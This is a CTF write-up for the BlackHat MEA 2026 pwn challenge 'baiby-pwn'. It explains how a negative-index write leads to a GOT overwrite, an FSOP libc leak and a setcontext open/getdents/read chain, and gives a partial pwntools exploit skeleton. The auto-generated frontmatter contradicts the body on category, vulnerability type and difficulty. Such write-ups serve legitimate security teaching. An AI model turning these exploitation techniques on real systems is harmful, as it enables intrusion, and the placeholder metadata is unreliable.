---
title: "baiby-pwn -- BlackHat MEA 2026"
contest: "Unknown CTF"
year: "2026"
difficulty: "medium"
vuln_type: "crypto_hash"
attack_chain: "c → text"
key_payload: "pwntools / from pwn import *"
one_liner: "baiby-pwn -- BlackHat MEA 2026"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-baiby-pwn -- BlackHat MEA 2026.full.md"
meta_path: "Unknown CTF-baiby-pwn -- BlackHat MEA 2026.meta.md"
images_removed: true
images_removed_count: 3
schema_version: "v3.1.0-GitHub-Import"
summary: "baiby-pwn -- BlackHat MEA 2026"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 4
images_count: 3
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/secopssite/BHMEA26/blob/main/pwn/baiby-pwn.md"
wp_author: "secopssite/ShadyHackers"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（BHMEA26）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: BHMEA26"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# baiby-pwn -- BlackHat MEA 2026

<div align="center">

# baiby-pwn -- BlackHat MEA 2026

![Difficulty](https://img.shields.io/badge/Difficulty-Hard-red?style=for-the-badge)
![Category](https://img.shields.io/badge/Category-PWN-blue?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Solved-brightgreen?style=for-the-badge)

</div>

> Educational, authorized CTF environment (BlackHat MEA Qualification CTF 2026).

## Challenge Information

| Field | Value |
|-------|-------|
| Name | baiby-pwn |
| Category | PWN |
| Difficulty | Hard |
| Solves | ~70 |
| Prompt | *"tainy bainary"* |
| Target | `tcp.flagyard.com:<PORT>` (pwn.red/jail, glibc 2.39) |
| Flag | per-instance — example: `BHFlagY{7e972e2c3d079ab499db13f678ebfbd0}` |

## Overview

A tiny binary whose only bug is an **unchecked negative index** (`arr[i]=v`). That single
negative-index write reaches both **GOT-adjacent data** (a raw write primitive) and the
**stdout `_IO_FILE` structure** (an FSOP address-leak). With libc + stack bases leaked,
a **`setcontext` chain** runs `open → getdents → read` to list the directory and read the
flag file.

## The binary

```c
long arr[8];                 // No PIE, at 0x404080
long getval(){char b[8]={};read(0,b,7);return atol(b);}
int main(){ ... while(1) switch(getval()){
   case 1: { long i=getval(), v=getval(); arr[i]=v; }   // arr[i]=v, i UNCHECKED (negative OK)
   case 2: memset(arr,0,sizeof(arr));
   default: return 0; } }
```

Protections: **Partial RELRO, stack canary, NX, No PIE**.

## Analysis

```text
Fault      : unchecked negative arr[i]  -> write anywhere below/around arr
Primitives : GOT write  +  stdout FSOP address leak
Recover    : libc base + stack base
Endgame    : setcontext -> open("/") -> getdents (find /flag-*) -> open -> read -> write
```

The negative index reaches GOT-adjacent data (raw write) and the `_IO_2_1_stdout_`
structure. Corrupting stdout's FILE fields turns a normal `puts`/write into an **address
leak** (classic FSOP), giving libc; the stack base follows. Then a **`setcontext(0)`**
pivot sets up register state to call the syscall chain that opens `/`, `getdents` to
discover the randomly-suffixed flag filename, opens it, reads it, and writes it back over
the socket.

> Note: our in-event solve used a GOT-hijack variant (redirect `memset`→`open` via
> ret2dlresolve, exfil over fd 0). That works too, but the official/cleaner path is the
> FSOP leak + `setcontext` chain above (and `getdents` avoids needing to hardcode the
> flag filename).

## Enumeration

```bash
sudo apt install -y gdb python3 python3-pip && pip3 install pwntools
cp baiby-pwn /tmp/ && cd /tmp
pwn checksec baiby-pwn                      # Partial RELRO, canary, NX, No PIE
objdump -R baiby-pwn                        # GOT layout
# stdout is at a fixed libc offset; the flag file is /flag-<md5>.txt (getdents finds it)
```

## Solution

```python
from pwn import *
context.binary = e = ELF("./baiby-pwn"); libc = ELF("./libc.so.6")
io = remote("tcp.flagyard.com", PORT)
ARR = 0x404080
def wr(idx, val):
    io.sendline(b"1"); io.sendline(str(idx).encode()); io.sendline(str(val & (2**64-1)).encode())

# 1) corrupt _IO_2_1_stdout_ via the negative-index write -> FSOP address leak -> libc base
# 2) leak/derive the stack base
# 3) write a setcontext frame; pivot -> open("/",...) -> getdents (locate /flag-*) ->
#    open(flag) -> read -> write(1, buf) back over the socket
io.interactive()
```

Full automated exploit (FSOP leak + setcontext `open/getdents/read`, using the preserved
libc): see the referenced `solve.py`.

## Flag

Per-instance. Example from a solved run: `BHFlagY{7e972e2c3d079ab499db13f678ebfbd0}`
(re-solve for your own instance).

## Notes / gotchas

- One unchecked negative index gives *both* a GOT write and (reaching `_IO_2_1_stdout_`)
  an FSOP leak — combine them for libc, then a `setcontext` chain does file I/O without a
  clean `ret` (works under Partial RELRO + canary + NX).
- `getdents` on `/` finds the random `/flag-<md5>.txt` name so you don't hardcode it.

## References

- Official author writeup + working solver:
  [stack1245/BlackHat-MEA-Qualification-CTF-2026](https://github.com/stack1245/BlackHat-MEA-Qualification-CTF-2026)
  → `pwn/baiby-pwn/` (`solve.py`, `writeup/en.md`, `analysis/original-write-up.md`,
  `instance.json`).

## Tooling

pwntools (`checksec`, `ELF`, FSOP + SigreturnFrame/`setcontext`), objdump/readelf, gdb.
